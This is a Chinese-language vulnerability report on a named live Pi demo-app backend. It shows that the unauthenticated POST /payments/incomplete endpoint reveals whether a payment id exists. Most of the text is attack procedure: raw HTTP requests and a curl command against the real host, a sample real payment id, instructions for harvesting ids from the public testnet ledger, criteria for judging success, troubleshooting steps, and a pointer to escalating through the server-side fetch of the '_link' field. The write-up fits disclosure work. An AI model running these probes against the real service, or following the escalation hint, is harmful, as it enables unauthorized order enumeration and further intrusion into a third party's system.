# Pi demo-app 后端 /payments/incomplete：未鉴权支付单存在性 oracle

## 0. 一句话

`POST /payments/incomplete` 没有会话校验，直接用请求体里的 `payment.identifier` 去订单集 `findOne`：

- 查不到 → `400 {"error":"not_found","message":"Order not found"}`
- 查到 → 进入后续 `_link`/memo 比对分支，返回 `400 {"error":"mismatch","message":"Payment id doesn't match"}`

因此匿名即可判别「某个 paymentId 是否属于该应用的已落单支付」，构成稳定的订单存在性 oracle。
不返回 amount / user_uid / txid 等订单字段，未达到「导出用户数据」。

## 1. 前置条件

- 目标 `https://backend.demo-app.minepi.com` 可达（部分出口直连超时，可走代理；代理导致假阴性时用 `--noproxy '*'` 对照）。
- 无需 Cookie / Token / 登录。
- 想验证「真实订单」时，paymentId 从 Pi 测试网公共账本取：
  `https://api.testnet.minepi.com/accounts/<APP_ACCOUNT>/transactions`，交易 memo 即 paymentId（28 字符）。

## 2. 请求

阴性对照（不存在的订单）：

```http
POST /payments/incomplete HTTP/1.1
Host: backend.demo-app.minepi.com
Content-Type: application/json

{"payment":{"identifier":"ZZZZZZZZZZZZZZZZZZZZZZZZZZZZ","transaction":{"txid":"probe","_link":"http://example.com/"}}}
```
→ `HTTP 400 {"error":"not_found","message":"Order not found"}`

阳性（真实订单 id）：

```http
POST /payments/incomplete HTTP/1.1
Host: backend.demo-app.minepi.com
Content-Type: application/json

{"payment":{"identifier":"pSGclbAk01GAYsQZXBZRbZFGKz9O","transaction":{"txid":"probe","_link":"http://example.com/"}}}
```
→ `HTTP 400 {"error":"mismatch","message":"Payment id doesn't match"}`

curl 等价：

```bash
curl -sS -X POST https://backend.demo-app.minepi.com/payments/incomplete \
  -H 'Content-Type: application/json' \
  -d '{"payment":{"identifier":"<paymentId>","transaction":{"txid":"probe","_link":"http://example.com/"}}}' \
  -w '\n[%{http_code}]\n'
```

对照（同主机同 id 的受保护路由）：

```http
POST /payments/approve HTTP/1.1
Host: backend.demo-app.minepi.com
Content-Type: application/json

{"paymentId":"<paymentId>"}
```
→ `HTTP 401 {"error":"unauthorized","message":"User needs to sign in first"}`

证明 400 的差异不是全局放行，而是 `incomplete` 路由特有。

## 3. 判据

- `not_found` = 该 paymentId 不在订单集（或格式长度不符）；
- `mismatch` = 订单存在，随后服务端抓取请求体 `_link` 并比对 memo（见同库 SSRF 条目）；
- 同一 id `mismatch`、随机 id `not_found`，交替多轮稳定复现 → oracle 成立；
- 匿名（无 Cookie / Authorization）即可命中 → 未鉴权成立。

## 4. 失败常见原因

- 全返回 `not_found`：id 不是该应用的订单 / 用 mainnet 账本去查 testnet 应用 / id 被截断。
- 全返回 `mismatch`：id 长度合法且 Mongo 里确实存在（概率极低），先确认 id 来源。
- `500 internal_error`：`_link` 不可达（服务端取址失败），换一个可达 URL 再看错误分支。
- 直连超时：改走代理；代理返回统一错误页时加 `--noproxy '*'` 对照。

## 5. 边界

仅存在性判别，不回显订单字段；不要据此宣称「导出用户数据」。要升级需配合 `_link` 服务端取址面，或拿到会话后走受保护路由。